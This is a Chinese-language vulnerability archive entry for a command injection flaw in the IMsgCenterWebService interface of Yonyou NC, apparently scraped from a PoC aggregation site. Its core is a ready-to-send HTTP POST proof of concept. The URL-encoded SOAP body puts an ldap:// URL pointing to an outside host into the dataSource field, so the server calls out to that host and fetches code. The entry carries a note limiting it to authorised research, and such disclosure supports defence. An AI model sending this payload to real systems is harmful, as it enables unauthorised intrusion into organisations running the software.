---
title: 用友NC IMsgCenterWebService命令注入漏洞
cve: ''
severity: 高危
type: Injection
vendor: 用友
product: 用友NC
published: '2024-07-18'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=744480
biupoc_url: https://poc.biu.life/ti/xMEK3__3p-mQz9K8XUU7FuDD5L_4FyYwm4g-Ooz9mBjCFJSQpFUSzHOZySbMeHqCb_eKRvhQrGdKOAu-yt6KEQpQkHudErR-5j8
references: []
---

# 用友NC IMsgCenterWebService命令注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xMEK3__3p-mQz9K8XUU7FuDD5L_4FyYwm4g-Ooz9mBjCFJSQpFUSzHOZySbMeHqCb_eKRvhQrGdKOAu-yt6KEQpQkHudErR-5j8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：Injection
- **影响产品**：用友NC
- **收录日期**：2024-07-18
- **PoC 状态**：Public

## 描述

用友NC存在命令注入漏洞，此漏洞是由于IMsgCenterWebService接口对用户请求中的数据验证不当导致的。

## PoC

```http
POST /uapws/soapRequest.ajax HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 625
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

ws=nc.itf.msgcenter.IMsgCenterWebService&soap=%3c%3fxml%20version%3d%221.0%22%20encoding%3d%22UTF-8%22%3f%3e%3cenv%3aEnvelope%20xmlns%3aenv%3d%22http%3a%2f%2fschemas.xmlsoap.org%2fsoap%2fenvelope%2f%22%20xmlns%3asn%3d%22http%3a%2f%2fmsgcenter.itf.nc%2fIMsgCenterWebService%22%3e%3cenv%3aHeader%2f%3e%3cenv%3aBody%3e%3csn%3auploadAttachment%3e%3cdataSource%3eldap%3a%2f%2fvanecomyhj.iyhc.eu.org%2fTest%3c%2fdataSource%3e%3cmsgtype%3e%3f%3c%2fmsgtype%3e%3cpk_sourcemsg%3e%3f%3c%2fpk_sourcemsg%3e%3cfilename%3e%3f%3c%2ffilename%3e%3cfile%3e%3f%3c%2ffile%3e%3c%2fsn%3auploadAttachment%3e%3c%2fenv%3aBody%3e%3c%2fenv%3aEnvelope%3e
```

独立文件：[`pocs/2024/2024_用友nc-imsgcenterwebservice命令注入漏洞.http`](../../pocs/2024/2024_用友nc-imsgcenterwebservice命令注入漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=744480
- 无
